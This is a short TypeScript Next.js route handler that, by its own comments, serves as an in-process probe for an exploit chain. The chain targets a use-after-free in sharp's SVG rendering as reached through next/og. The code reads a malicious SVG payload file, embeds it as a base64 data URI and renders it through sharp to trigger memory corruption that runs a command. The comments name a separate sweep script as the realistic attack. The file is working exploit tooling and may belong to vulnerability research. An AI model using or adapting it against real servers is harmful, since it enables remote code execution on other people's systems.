// In-process probe of the chain: feeds the landing payload to sharp exactly
// the way next/og would, inside the real Next.js server process. Heap-state
// dependent like every shot of this UAF (see README): a hit execve()s the
// command, so the HTTP response never returns — /tmp/next1646-pwned is the
// proof. fire.py's /og sweep is the realistic attack; this route is the
// debugging probe.
export const runtime = 'nodejs';
export const dynamic = 'force-dynamic';

export async function GET() {
  const fs = await import('node:fs');
  const sharp = (await import('sharp')).default;
  const payload = fs.readFileSync(`${process.cwd()}/public/pwn-pad23171.svg`);
  const svg = `<svg xmlns="http://www.w3.org/2000/svg" width="1200" height="630">
  <rect width="1200" height="630" fill="#8B5CF6"/>
  <image x="100" y="100" width="64" height="64" href="data:image/svg+xml;base64,${payload.toString('base64')}"/>
</svg>`;
  const out = await sharp(new TextEncoder().encode(svg)).resize(1200).png().toBuffer();
  return Response.json({ ok: true, bytes: out.length });
}
